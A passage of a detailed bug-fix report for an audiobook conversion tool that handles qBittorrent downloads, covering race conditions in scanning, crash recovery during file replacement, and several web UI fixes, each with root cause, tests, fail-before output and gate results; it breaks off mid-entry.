  work disk until someone removes it by hand. One option is to accept an empty `attempt.owner` in a
  correctly named `attempt-<32 hex>` directory as legacy proof. That is a weaker test than the
  reviewer asked for, so it is left for you to decide.

## 2026-12-29-core-3 — HIGH BUG — A torrent added during a scan can be converted before it finishes

Target `pass/wq-2026-12-29-core-3` in `/opt/data/wt-wq-2026-12-29-core-3`, base `b492a03`, fix commit
`731dfbd`. Source `review-2026-12-29-core-cef7bd6.md`. The cited lines resolve at the base:
`daemon.py:163-176` calls `claims.load()` before `ingest.discover()` and passes `claims=claims` into
`process_unit`, and `pipeline.py:1724-1738` relists only `if fresh_claims and claims.completed(unit)`.

**Root cause.** A scan read qBittorrent once, before it listed the ingest folder, and never asked
again. If the watcher handed a torrent to the client and recorded its hash after that read, the
torrent was in neither `by_path` nor `incomplete`. `claims.deferred(unit)` was False, the scan's
claim map was not fresh so there was no relist, and the first playable track was checked (and, with
a matching name, converted) as the whole book. That row then blocked the complete download.

**What changed**
- `audiobind/provenance.py` `Claims`:
  - The state reads are split out of `_read()` into `_watching()`, unchanged.
  - `_read()` records `watched`, the set of hashes the read covered. It is set before the client
    call, so an unset or down client is not retried for each book. It also records `done`, the
    paths of the torrents it saw complete.
  - New `refresh()`. It reads state only. If a hash appeared that the last read did not cover, it
    asks the client once more: an incomplete new torrent is deferred, and a path that completed
    only now goes into `late`. If that second read fails, the claims already read stand.
  - New `completed_late(unit)`.
- `audiobind/daemon.py` `scan_once`: calls `claims.refresh()` right after discovery, before the
  deferral filter.
- `audiobind/pipeline.py` `_process_unit`: for a scan's claim map it calls `claims.refresh()`
  before the deferral check. A unit whose torrent completed only in a refresh is relisted through
  `ingest.find_ingest_unit`, the same path a manual action already took. The manual path is
  unchanged.
- No new hash means no extra client request. `test_one_qbittorrent_read_per_scan_not_per_unit` and
  the `calls == [[H1]]` assertions still hold.
- Docs: `docs/acquisition.md` (watch folder paragraph) and the `provenance.py` module docstring.

**Tests**: new class `TestTorrentAddedDuringAScan` in `tests/test_provenance.py`.
- `test_a_torrent_added_before_the_folder_is_listed_waits_for_completion`: the torrent and its hash
  land while `discover()` runs, at 30%. No row and no encode. The client is asked once, the next scan
  still defers it, and once it is complete it converts with both files.
- `test_a_torrent_that_finishes_after_the_first_read_is_relisted_before_conversion`: the torrent
  completes, and its last file lands, as the second read answers. It converts with `n_files == 2`
  and is pinned to the downloaded ASIN.
- `test_a_hash_recorded_after_listing_still_defers_the_book_when_its_turn_comes`: the files are
  listed, and the hash is recorded while the book before it is processed. It is still deferred.
- `test_a_failed_second_read_keeps_the_claims_already_read`: one request, not one per book, and
  `by_path` is kept.
- `test_no_new_torrent_means_no_second_client_read`: a guard. It passes before and after.

Fails before, passes after. The edited test file was run against a `git archive` copy of base
`b492a03` (`/tmp/wq-2026-12-29-core-3_base.py`):

```
FAIL: test_a_hash_recorded_after_listing_still_defers_the_book_when_its_turn_comes
AssertionError: UnitState(path='ingest:Release.Group.Vegas.Nights.2014-GRP', status='review', ... files=1 ...) is not None : a partial download was checked as a book
FAIL: test_a_torrent_added_before_the_folder_is_listed_waits_for_completion
AssertionError: UnitState(path='ingest:Release.Group.Vegas.Nights.2014-GRP', status='review', ... files=1 ...) is not None : a partial download was checked as a book
FAIL: test_a_torrent_that_finishes_after_the_first_read_is_relisted_before_conversion
AssertionError: 0 != 1
ERROR: test_a_failed_second_read_keeps_the_claims_already_read   (no Claims.refresh at base)
Ran 5 tests
FAILED (failures=3, errors=1)
```

Other checks at the fix:
- `python3 -m unittest tests.test_provenance -q` gave `OK`. The doc-reading and ingest test files
  (13 modules, 375 tests) gave `OK`.
- `python3 -m tests.matchbench` gave `GATE: PASS`, with 0 decision changes and 431/431 searches.
- `ruff check --statistics` is identical to HEAD (1136 findings, 1045 E501), and no added line is
  over 110 characters.

While working, a stub `NoClaims` in `tests/test_match_batch4.py` lacked `completed_late`. The manual
path is therefore kept exactly as it was: `completed()` is called only for a fresh map, and
`completed_late()` only for a scan's map. The stub was not changed.

**Gate** (the brief's three commands, on an isolated `git archive` copy of `731dfbd`, run by
`/opt/data/briefs/tools/wq_2026-12-29-core-3_gate.py`; logs in
`/opt/data/briefs/gates/wq-2026-12-29-core-3-731dfbd/`):

```
gate for 731dfbd (isolated copy /opt/data/briefs/gates/wq-2026-12-29-core-3-731dfbd/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5201 tests in 1231.545s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

**Needs decision** (the safe part is done; nothing here was guessed)
- **The handoff window.** The watcher calls `add_torrent` first and records the hash afterwards
  (`settle_tracker_handoff`). qBittorrent can start writing files in between. If an ingest unit is
  processed in exactly that window, it is still unknown and is not deferred. The fix rechecks at
  every unit, so the window is now only the time between the add and the recording. Closing it
  fully would mean holding all ingest units while a `tracker_handoffs` row is open, or recording a
  pending hash before the add. Both change the watcher's handoff contract, so the owner decides.
- **The client is down for the second read.** A torrent first seen in a refresh that cannot reach
  qBittorrent has no known path, so it is not deferred. That matches the documented behaviour when
  the first read fails ("unclaimed, non-deferred units are matched by name this scan"). A stricter
  rule, such as holding every unclaimed ingest unit while a new hash is unanswered, is a policy
  call.
- **The prefetch lookahead.** `PREFETCH.schedule(next_eligible(...))` can still do a read-only
  catalogue lookahead for a unit that a later refresh will defer. Nothing is converted or written
  for it; it is noted only for completeness.

Not done, per the brief: no version bump, CHANGELOG, tag, push, merge, docker or deploy.

## 2026-12-29-core-1 — HIGH BUG — A crash during replacement can leave the original audiobook missing

Target `pass/wq-2026-12-29-core-1` in `/opt/data/wt-wq-2026-12-29-core-1`, base `cef7bd6`, fix commit
`cc28504`. Source `review-2026-12-29-core-cef7bd6.md`. The cited lines resolve at the base:
`pipeline.py:1081-1102` is the backup-then-place loop in `_publish_recorded`, and `pipeline.py:891-920`
is the rollback in `_settle_publication`.

**Root cause.** Publication renames each existing destination to its backup (`os.rename(name, backup)`)
before it places any new file. Rollback checks every destination in `plan["writes"]` order. It raised
`PublicationRecoveryError` at the first one it could not prove, where the backup is missing and the
file differs from `before`. The raise came before any restore ran. Take a crash right after the
`.m4b` was renamed to its backup, followed by another process rewriting `metadata.json` before the
restart. Recovery reached `metadata.json` (no backup, changed), raised, and quarantined the attempt.
The intact `.m4b` backup was never moved back, so the book was missing at its path. The in-process
collision check at `pipeline.py:1082-1085` reaches the same rollback and had the same gap.

**What changed** (`audiobind/pipeline.py` `_settle_publication`, `docs/development.md`):
- An unprovable destination goes on an `unresolved` list instead of raising immediately.
- Every restore that still proves itself then runs as before. That means backups whose identity
  matches `before`, and our own new files (`before` is None, current is `expected`) that are removed.
  The cross-filesystem copy handling and the external-replacement `conflict-` set-aside are unchanged.
- If anything is unresolved, the folder is fsynced and `PublicationRecoveryError` is raised. Its
  message is `Cannot restore <path>: its publication backup is missing`, once per unresolved path and
  joined with `; `. `_recover_publications` quarantines the attempt with that reason, so the reason
  names only the paths left for review. The staging folder is left on disk, as for any quarantine.
- `docs/development.md` (Publication is journaled): it said a missing backup was "detected before
  rollback changes any files". It now describes restoring the verified backups and quarantining the
  rest.

**Tests** (`tests/test_p0_08_publication.py`, which interrupts the real renames and reopens SQLite):
- new `test_sidecar_changed_after_crash_still_restores_audio_backup` covers the brief's scenario.
  The process dies right after `Project Hail Mary.m4b` → `.m4b.bak-*`, and `metadata.json` is then
  rewritten. After recovery, the `.m4b` holds the original bytes again. The `.mp3` and `cover.jpg` are
  untouched originals, and `metadata.json` keeps the outside edit. No `*.bak-*` is left over. The
  quarantine reason names `metadata.json` but not the `.m4b`, and nothing is pending.
- `test_missing_backup_quarantines_without_touching_files` is renamed to
  `test_missing_backup_restores_the_rest_and_quarantines_it` and updated. It crashes after the first
  audio placement and deletes the `metadata.json` backup. It used to assert that recovery changed no
  file, which was exactly the old all-or-nothing behaviour this finding rejects. It now asserts that
  `.m4b`, `.mp3` and `cover.jpg` are back to the originals, `metadata.json` is absent, and the reason
  names only `metadata.json`. The rest of the test is kept: the other book still converts, dismiss
  needs confirm, and dismissing leaves the files as they are. The snapshot for that last check is
  now taken after recovery.

Fails before, passes after. The edited test file was run against a `git archive` copy of base
`cef7bd6` (`/tmp/wq-2026-12-29-core-1_failbefore.py`):

```
ERROR: test_sidecar_changed_after_crash_still_restores_audio_backup (...)
FAIL: test_missing_backup_restores_the_rest_and_quarantines_it (...)
AssertionError: b'updated-m4b' != b'original-m4b' : Project Hail Mary.m4b
Ran 4 tests in 0.514s
FAILED (failures=1, errors=1)
exit 1
```

(At base, the ERROR is the missing original `.m4b`: `primary.read_bytes()` cannot find the file.) At
the fix, `python3 -m unittest tests.test_p0_08_publication -v` gave `Ran 4 tests ... OK`.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-29-core-1_gate.py cc28504 cef7bd6`, isolated
git-archive copy, logs in `/opt/data/briefs/gates/wq-2026-12-29-core-1-cc28504/`):

```
gate for cc28504 (isolated copy /opt/data/briefs/gates/wq-2026-12-29-core-1-cc28504/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5196 tests in 1200.041s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

`ruff check --statistics .` is identical at `cc28504` and base `cef7bd6`: 1136 findings, including
1045 E501, 26 I001, 19 F401, 16 B905 and 4 F541, and no `invalid-syntax`. Matchbench was not run,
because no matching, tiering or unit-selection code changed.

**For the owner (not changed, outside this finding):**
- Quarantine is still recorded per attempt and holds the whole output folder
  (`quarantined_publication_folders` uses the stage's parent). "Only the unresolved paths" is
  implemented in what recovery leaves undone and in what the reason names. The folder lock is not
  narrowed to single files. Narrowing it would change what Replace, Delete and conversion are
  allowed to do next to an unresolved file, and that is a product decision.
- A recovery whose only problem was an outside edit to a sidecar (for example `metadata.json`
  rewritten by ABS) still quarantines, now with the audio restored. Whether such an edit should
  be accepted silently is also a product decision.

---

# FIXES — pass/wq-2026-12-26-web-9

## 2026-12-26-web-9 — MED BUG — The ASIN field can display the previous match as the current pin

Target `pass/wq-2026-12-26-web-9` in `/opt/data/wt-wq-2026-12-26-web-9`, base `3cd6e10`, fix commit
`8dc2357`. Source `review-2026-12-26-web-2a6c08f.md`. The line numbers cited had drifted at the base.
`web.py:11148` was really `render_detail`'s `actions` block (`av=_attr(unit.asin or "")`, base 11906,
with `asin_pin = state.get_asin_override(path)` at base 11619). `state.py:1218-1224` was really
`set_asin_override` (base 1271-1287), which writes `asin_override` and never touches `asin`.

**Root cause.** The book window filled the ASIN box from `unit.asin`, which is the last match. It
filled `data-saved-asin` from the same value. A pin is stored separately in `asin_override`. When a
pin was queued, or its re-check failed, `asin` still held the old match. The box then showed the old
edition beside a locked ASIN chip, so it read as the current pin. Pressing **Choose the exact Audible
edition** again re-pinned that old edition. Convert re-audits against `asin_override`
(`pipeline.py:1759`), so the box's "saved" value also disagreed with what Convert would use.

**What changed** (`audiobind/web.py` `render_detail`, one CSS line, `docs/using.md`):
- The box's `value` and `data-saved-asin` now come from `asin_pin or unit.asin`.
- When a pin exists and the last match is a different ASIN (compared case-insensitively),
  `<span class="ab-pinmatched">Last matched edition: <ASIN></span>` is shown after the lock chip.
  The label is not shown when there is no pin, when the pin equals the match, or when there is no
  match yet.
- `.ab-pinmatched` gets the same muted 13px style as `.ab-pinhint`.
- `docs/using.md` (book window, Match tab): the box shows the edition you chose, and names the
  last match when the two differ.

**Tests:** new `tests/test_web_9_asin_box_shows_pin.py`, 4 tests running `render_detail` on a real
`State`:
- a queued pin (`asin` OLD, `asin_override` NEW): the box and `data-saved-asin` show NEW, OLD is not in
  the box, and the label names OLD.
- no pin: the box shows the match and there is no label.
- a pin that matches (differs only in case): no label.
- a pin with no match yet: the box shows the pin and there is no label.

Fails before, passes after. `tests/test_web_9_asin_box_shows_pin.py` was run against a `git archive`
copy of base `3cd6e10` (`/tmp/wq_2026-12-26-web-9_base_check.py`):

```
rc 1
FAIL: test_a_pin_that_matched_needs_no_second_label
FAIL: test_a_pin_with_no_match_yet_fills_the_box
FAIL: test_a_queued_pin_fills_the_box_and_names_the_last_match
Ran 4 tests in 0.082s
FAILED (failures=3)
```

(The no-pin case passes at base too, as it should, since behaviour there is unchanged.) At the fix,
the new tests plus `test_ux5_convert_uses_saved_edition`, `test_book_tabs_doc` and `test_csrf` gave
`Ran 30 tests ... OK`.

**Preflight on the working tree:** no added line over 110 characters. `ruff check --statistics
audiobind/web.py` is the same at base and fix (267 E501, 1 UP032, 1 UP037, 1 I001), and
`ruff check` on the new test file passes.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-26-web-9_gate.py 8dc2357`, isolated
git-archive copy, logs in `/opt/data/briefs/gates/wq-2026-12-26-web-9-8dc2357/`):

```
gate for 8dc2357 (isolated copy /opt/data/briefs/gates/wq-2026-12-26-web-9-8dc2357/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5195 tests in 1375.232s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

**For the owner (not changed, outside this finding):** Convert's confirmation (`data-edition`, from
`edition_label`, `web.py:5005`) and the row menu's Convert still name `unit.asin`. While a pin is
queued, that is the last match, but Convert re-audits against the pin, so the confirmation can name
the old edition. The root cause is the same `asin` / `asin_override` split. Changing what the
confirmation says is a separate UI decision, so it is left for a finding of its own.

---

# FIXES — pass/wq-2026-12-26-web-8

## 2026-12-26-web-8 — MED UX — A manual action can reload over another book's unsaved edits

Target `pass/wq-2026-12-26-web-8` in `/opt/data/wt-wq-2026-12-26-web-8`, base `dbbeb7e`, fix commit
`b7a50c3`. Source `review-2026-12-26-web-2a6c08f.md`. The cited `web.py:1859-1875` had drifted to
`abUnitOutcome` / `abSettleUnit` at 1865-1890 at the base. The two quoted reloads were
`abSettleUnit(body.path, () => location.reload())` in `abUnitAction` (base 1996) and
`setTimeout(() => location.reload(), 700)` in `abUseEdition` (base 2284). The redownload / dismiss
quarantine branch of `abUnitAction` (base 1987, `setTimeout(() => location.reload(), 1600)`) had the
same flaw and is covered too.

**Root cause.** A manual action reloads the page to show its result, but seconds later: after
`abSettleUnit` sees the book move (up to 15 s), or 700 ms / 1600 ms after the answer. Those reloads
called `location.reload()` directly. The background reloads go through `abBusy()` /
`abPlaceLocked()`, and these skipped them. In that gap the owner can close the window, open another
book and type into it, open a row menu or the delete confirmation. All of that was thrown away, and
the outcome toast (`abUnitOutcome`) went with it.

**What changed** (`audiobind/web.py`, `SCRIPT` only):
- New `abActionReloader()`, called as the action is sent (before `fetch`). It captures `abBookSeq` and
  the focused element and its value, and returns the reload function. That function:
  - saves the outcome as `abFlash`. The existing `abShowFlash()` shows it again on the reloaded page.
  - holds the reload (re-checked every 1 s) while any of these is in use: a book window other than the
    one the action came from (`abBookOpen() && abBookSeq !== seq`), a row menu, `#ab-modal` / `abHoldReload`
    (`abModalOpen()`), any `dialog[open]`, or a focused INPUT/TEXTAREA/SELECT. Those are the `abBusy()` and
    `abPlaceLocked()` checks.
  - does not count the action's own context: its window still open on the same book (same
    `abBookSeq`), and the box Enter was pressed in (`abEnterClicks` keeps focus there) while its value is
    unchanged. Otherwise Enter in the ASIN box would hold its own reload forever.
  - reloads at most once.
- `abSettleUnit` passes the outcome sentence to `done(said)`. Its toast is unchanged.
- `abUnitAction`: `reload(said || waiting)` after the settle (the F09 "Waiting to start - ..." line is the
  fallback when the book never moved). The redownload / dismiss branch reloads with
  `reload(out.res.message || '')`, still after 1600 ms. That one-line `if` is now three lines.
- `abUseEdition`: still 700 ms, then `reload('Edition <ASIN> chosen - re-checking this book against it.')`.

**Tests:**
- New `tests/test_web_8_action_reload.py` (11 tests). A node harness runs the served
  `abActionReloader`, `abBookOpen`, `abMenuOpen`, `abModalOpen`, `abSettleUnit`, `abUnitAction` and
  `abUseEdition` against a fake DOM:
  - each holding condition (another book's window, the delete confirm, a menu, a dialog, typing) holds
    the reload until it clears.
  - the action's own window and its unchanged Enter box do not hold it. An edited own box does.
  - one reload per action, and the outcome is kept as `abFlash`.
  - end to end: a Re-check during which the owner opens another book and types; Choose the edition,
    after which the owner closes the window and opens the delete confirm.
  - wiring: neither function contains `location.reload`, and the reloader is taken before `fetch`.
- The harnesses that extract `abUnitAction` stub `abActionReloader` (one line each):
  `test_audit_p3`, `test_f09_queued_toast`, `test_redownload_not_queued`,
  `test_ux5_convert_uses_saved_edition`, `test_ux_1_quarantine_dismiss`. `test_manual_outcome`'s
  wiring literal now reads `abSettleUnit(body.path, said => reload(said || waiting));`.

Against the base source (git-archive of `dbbeb7e` with only the new test file copied in,
`/tmp/wq-2026-12-26-web-8_base.py`). The harness skips the reloader-only cases when the function is
missing, so the end-to-end cases run against the old code:

```
ERROR: test_a_delete_confirmation_holds_it
ERROR: test_a_menu_or_a_dialog_holds_it
ERROR: test_another_book_s_window_holds_it_until_it_closes
ERROR: test_one_action_reloads_once
ERROR: test_the_action_s_own_window_does_not_hold_the_reload
ERROR: test_the_box_enter_was_pressed_in_does_not_hold_it_unless_edited
ERROR: test_typing_in_a_box_holds_it
FAIL: test_a_recheck_waits_for_another_book_s_edits_and_keeps_its_outcome
AssertionError: 1 != 0 : the reload landed on another book's unsaved edits
FAIL: test_choosing_an_edition_waits_for_a_delete_confirmation
AssertionError: 1 != 0 : the reload interrupted a delete confirmation
FAIL: test_with_nothing_in_use_it_reloads_and_keeps_the_outcome
AssertionError: 'nothing open' not found in {'recheck': {'heldReloads': 1, 'flash': None, ...
FAIL: test_manual_actions_no_longer_reload_bare
AssertionError: 'location.reload' unexpectedly found in "function abUnitAction(btn, action) {...
Ran 11 tests in 0.028s
FAILED (failures=4, errors=7)
```

At the fix: `Ran 11 tests ... OK`. The touched harness files plus `test_non_json_refusal`,
`test_ui_a1`, `test_editions` and `test_match_evidence`: `Ran 150 tests in 12.512s OK`.

**Gate** (`/tmp/wq-2026-12-26-web-8_gate.py` on the worktree at `b7a50c3`; log
`/tmp/wq-2026-12-26-web-8_gate.log`, last lines of each step):

```
HEAD b7a50c3

$ python3 -m unittest discover -s tests -q
exit 0 after 1297 s
----------------------------------------------------------------------
Ran 5191 tests in 1294.957s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
exit 0 after 2 s
  ok   asset wizard.a057c065c6fb720e.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .
exit 0 after 0 s
All checks passed!
```

(The runner appends stderr after stdout. The ALLOWED_HOSTS notice and "watcher test (tracker) failed:
AssertionError" lines after `FAILURES: none` in the log are verify-page's expected stderr. Its last
stdout line is `FAILURES: none`.)

Ruff: `ruff check --statistics tests/test_web_8_action_reload.py` reports no findings. No added line is
over 110 characters. Splitting the redownload/dismiss `if` removes one pre-existing E501 in `web.py`.

Matchbench was not run. Matching, tiering and unit selection were not touched.

**Needs decision:**
- The top-bar controls (`abControl`: Re-match every book, Stop, Pause/Resume, Dry run) still call
  `setTimeout(() => location.reload(), delay)` 250-500 ms after `/api/control` answers. The pattern is
  the same, but they are outside the cited lines. Routing them through `abActionReloader()` is a
  two-line change, and the owner's call.
- The delete confirmation's own reloads (`abModalConfirm`, 500 ms after a finished delete) were left
  alone. They are the confirmation's own outcome, already kept as `abFlash`.
- A held reload keeps waiting while the search box has focus, the same as the background reloads in
  `abBusy()`. Its outcome is already toasted and saved, so the reload only refreshes the rows.

# FIXES — pass/wq-2026-12-26-web-7

## 2026-12-26-web-7 — MED BUG — The wizard can overwrite a newer client address with a stale loopback result

Target `pass/wq-2026-12-26-web-7` in `/opt/data/wt-wq-2026-12-26-web-7`, base `142427c`, fix commit
`6b14aa5`. Source `review-2026-12-26-web-2a6c08f.md`. The cited `wizard.py:213-241` still resolves
(`test_client`). By now the loopback write goes through `config.save_settings(..., follow=("qbit_pass",))`
(web-2/web-3), not through the review's `state.set_meta("setting_qbit_url", stored)`, but the write was
still unconditional. The cited `web.py:10235-10252` had drifted. The browser assignment
`if (b.saved_url) document.getElementById('ab-wiz-url').value = b.saved_url;` is in
`abWizardClientTest()` at `web.py:10652`.

**Root cause.** `test_client` read the settings, probed for several seconds, and then wrote what it
found without checking that the settings were still the ones it had tested. A second tab could save
another address during the test, or the user could correct the box and save it. Either way the late
loopback result replaced that address, even for `second["kind"] == "auth"`, and
`record_client_outcome` stored a pass or fail verdict for a connection the test never tried. The page
then copied `saved_url` into the address box, whatever the user had typed there since.

**What changed:**
- `config.save_settings(state, written, follow=(), expect=None)`: when `expect` ({Config name: text})
  is given, the write happens only if those names still read the same inside the write's own
  `meta_transaction`. Otherwise nothing is written and the call returns `None`. On success it returns the
  names as they read after the write. Without `expect` the behaviour is unchanged.
  New `config.stored_texts(state, names)` reads them from the DB, not from the published map.
- `watcher.record_client_outcome(state, ok, tested=None) -> bool`: with `tested` it stores the verdict
  only if `CLIENT_CONNECTION_SETTINGS` still match, checked in one transaction. The Settings-tab caller
  (`web.py` test-qbit route) still passes no `tested`, so its behaviour is unchanged.
- `wizard.test_client`: snapshots `client_effective_values()` before probing. It passes the snapshot as
  `expect` to the loopback save. After a successful save it uses the post-save values for the verdict
  check. If either check fails, `stale: True` is set, the loopback is not saved (`saved_url` stays `""`),
  no verdict is recorded, and the message says so ("... so <loopback> was not saved: test again" /
  "... so this result was not kept: test again"). `stale` is a new key in every answer.
- `abWizardClientTest()`: remembers the address box and chosen client at submission. It replaces the
  box with `saved_url` only while both still hold those values. A `stale` answer is shown as
  `ab-warn`, not `ab-good`.

**Tests** (`tests/test_wizard_step2.py`, 9 new):
- `TestAStaleResult` (the other request is simulated by a `save_settings` call inside the fake client
  factory, timed to the probe of the given address):
  - `test_an_address_saved_during_the_loopback_retry_is_kept`: the review's scenario. A newer address is
    saved during the loopback probe. It survives, `saved_url == ""`, and no verdict is recorded.
  - `test_a_login_saved_during_the_loopback_retry_is_kept_too`: the `auth` branch, with the user name
    changed mid-test.
  - `test_a_verdict_for_settings_changed_during_the_test_is_not_recorded`: no loopback involved. The
    first probe succeeds, but the address changed while it ran.
  - `test_unchanged_settings_keep_the_loopback_and_record_the_verdict`: the guard. The loopback is
    saved, the verdict is `passed`, and the password moved with the address.
  - `test_the_conditional_save_writes_nothing_when_a_value_moved`: the `expect=` contract, plus the
    unconditional default.
- `TestTheBoxKeepsALaterEdit` (node harness running the served `abWizardClientTest`): an untouched box
  takes the loopback; an address typed during the test is kept; another client chosen during the test
  keeps its box; a stale answer is `ab-fb ab-warn`.

Against the base source (git-archive of `142427c` with only the new test file copied in,
`/tmp/wq-2026-12-26-web-7_prefix_check.py`):

```
ERROR: test_a_verdict_for_settings_changed_during_the_test_is_not_recorded
ERROR: test_the_conditional_save_writes_nothing_when_a_value_moved
ERROR: test_unchanged_settings_keep_the_loopback_and_record_the_verdict
FAIL: test_a_login_saved_during_the_loopback_retry_is_kept_too
FAIL: test_an_address_saved_during_the_loopback_retry_is_kept
FAIL: test_a_stale_answer_is_a_warning_not_a_success
FAIL: test_an_address_typed_while_the_test_ran_is_kept
FAIL: test_another_client_chosen_while_the_test_ran_keeps_its_box
Ran 9 tests in 4.932s
FAILED (failures=5, errors=3)
```

The three ERRORs are the missing `stale` key or `expect=` argument at the base. The one test that
passes at the base is `test_an_untouched_box_takes_the_saved_loopback`, which is the baseline
behaviour and should pass either way.

**Gate** (`briefs/tools/wq_2026-12-26-web-7_gate.py 6b14aa5`, isolated git-archive copy; logs in
`/opt/data/briefs/gates/wq-2026-12-26-web-7-6b14aa5/`):

```
gate for 6b14aa5 (isolated copy /opt/data/briefs/gates/wq-2026-12-26-web-7-6b14aa5/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5169 tests in 1467.008s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

Ruff statistics for the five touched files, HEAD vs tree (`briefs/tools/wq_2026-12-26-web-7_ruffbase.py`):
E501 354 → 353 (one docstring line rewrapped). I001 4, UP031 3, UP032 1, UP037 1 and F401 1 are
unchanged. No new findings.

Matchbench was not run. Matching, tiering and unit selection were not touched.

**Needs decision:**
- The Settings → Watcher "Test qBittorrent" route (`web.py`, `target == "qbit"`) has the same shape: it
  probes, then calls `record_client_outcome(self.state, answer["ok"])` without `tested`, so a save
  landing during that test can also get a verdict it did not earn. It never writes an address, so it
  cannot overwrite one. It is outside this finding's cited lines and was left unchanged. Guarding it is a
  two-line change: snapshot `watcher_mod.client_effective_values()` before `probe_qbit_report()` and
  pass `tested=`. Owner's call whether that belongs to a separate finding.
- An answer with `stale: true` still reports `ok` as the probe found it (the HTTP status is 200 when
  it signed in). It is accurate about the settings that were tested, and the page shows it as a
  warning. Whether a stale answer should be forced to `ok: false` / 502 instead is an owner choice.

# FIXES — pass/wq-2026-12-26-web-6

## 2026-12-26-web-6 — MED BUG — The first library poll can leave a completed conversion showing as active

Target `pass/wq-2026-12-26-web-6` in `/opt/data/wt-wq-2026-12-26-web-6`, base `529823b`, fix commit
`7317fe9`. Source `review-2026-12-26-web-2a6c08f.md`. The brief's line numbers had drifted. At the
base, the first-poll baseline is `abWatchState()` in `web.SCRIPT` (`web.py:3217-3237`). The page's
separate `CONTROL` reads are in `render()`: `in_flight_units()` at 12081 for the excluded rows, then
`CONTROL.running` (Pause, Stop and the strip), `CONTROL.queue_snapshot()`, `MANUAL_QUEUE.waiting()`,
`CONTROL.progress`, `CONTROL.current_title` and `CONTROL.current_unit` at 12405-12449.
`control.py:291-294` is now `dequeue()` at 293-302. A queue entry leaves through it without writing
to State, so `rev` does not move.

**Root cause.** The library page read the encoder field by field at different moments. The page's
first `/api/state` answer then became the poll baseline whenever its `rev` equalled `AB_REV`, and
nothing compared it with the strip the page had drawn. A "Waiting to convert" or "Getting ready"
strip (no `ab-qfill`) for an entry that left the queue before the first poll was taken as the
baseline. So the strip stayed, its book stayed out of the rows, and `tick()` returned `idle`.

**What changed:**
- `web.control_view()`: one reading of the encoder (`running`, `current_unit`, `current_title`,
  `progress`, `queue`, `waiting`). `render()` builds the excluded rows, the Pause and Stop buttons,
  the encode strip and the new `AB_CTL` page datum from it. `in_flight_units(ctl=None)` takes that
  reading. Its other callers (`rail_counts`, `_rail_numbers`) are unchanged.
- `AB_CTL` in `ab-data`: `running`, `current_unit`, the queue's units and the waiting units, in the
  same shape as `/api/state`.
- JS `abCtlSig()` reads both the same way. In `abWatchState()`, a first answer whose signature
  differs from `AB_CTL` counts as "behind", like a moved `rev`. The baseline becomes `''`, so the page
  reloads when no book window is open, and keeps the change pending until it does.
- Pages without `AB_CTL` behave exactly as before.

**Tests** (`tests/test_audit_p7_poll.py`, 4 new; `tests/test_audit_p5_csp.py` key list gets `AB_CTL`):
- `test_a_queue_entry_that_ended_before_the_first_poll_is_not_the_baseline`: the review's scenario.
- `test_an_encode_that_ended_before_the_first_poll_is_not_the_baseline`: with a book window open; it
  reloads after the window closes.
- `test_a_first_poll_matching_the_drawn_strip_is_the_baseline`: guard. It passes before and after.
- `test_the_page_draws_its_strip_rows_and_baseline_from_one_control_reading`: one
  `queue_snapshot()` per render, `AB_CTL` carries the queue, and the queued row is not drawn.

Against the base `web.py` (the harness's `abCtlSig` lookup stubbed, because the base has none):

```
FAIL: test_a_queue_entry_that_ended_before_the_first_poll_is_not_the_baseline
AssertionError: {'first': 'idle', 'reloads': 0} != {'first': 'active', 'reloads': 1}
FAIL: test_an_encode_that_ended_before_the_first_poll_is_not_the_baseline
AssertionError: {'first': 'idle', 'whileOpen': 0, 'after': 0} != {'first': 'active', 'whileOpen': 0, 'after': 1}
ERROR: test_the_page_draws_its_strip_rows_and_baseline_from_one_control_reading   (KeyError: no AB_CTL)
Ran 22 tests
FAILED (failures=2, errors=1)
```

**Gate** (`briefs/tools/wq_2026-12-26-web-6_gate.py 7317fe9`, isolated git-archive copy; logs in
`/opt/data/briefs/gates/wq-2026-12-26-web-6-7317fe9/`):

```
$ python3 -m unittest discover -s tests -q
  Ran 5160 tests in 1206.724s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The first gate run, on the pre-amend sha `2c320f0`, was red. It ran 5160 tests with one failure,
`test_audit_p5_csp…test_library_data_block_is_json_and_cannot_close_itself`, because that test pins
the exact `ab-data` keys and `AB_CTL` is new. The key list was updated and folded into the fix
commit, and the gate above was re-run from scratch on `7317fe9`. No `+110`-char lines were added. Not
run: matchbench (nothing in matching, tiering or units changed) and full `ruff check .` (ruff is not
on PATH here; the brief's `--select` gate ran through the hardcoded binary).

**Left for the owner (not changed):** the problem is fixed only at the first poll, as the finding
asks. After the baseline, the poll signature (`counts|running|rev|scan|waiting`) still has no queue
units. An entry that leaves `CONTROL`'s queue later, without a `rev` or waiting-list change (for
example a "Getting ready to convert" claim released with no write), can still leave its strip up
until something else moves. Adding the queue units to `sig` would close that, at the cost of one
more reload per manual claim. That is a choice about poll behaviour, so I left it to you.

## 2026-12-26-web-13 — MED PERF — Opening one book rebuilds the whole series shelf and reads the entire wishlist

Target `pass/wq-2026-12-26-web-13` in `/opt/data/wt-wq-2026-12-26-web-13`, base `1190025`, fix commit
`a9807ab`. Source `review-2026-12-26-web-2a6c08f.md`. The brief's `web.py:11150-11151` had drifted. At
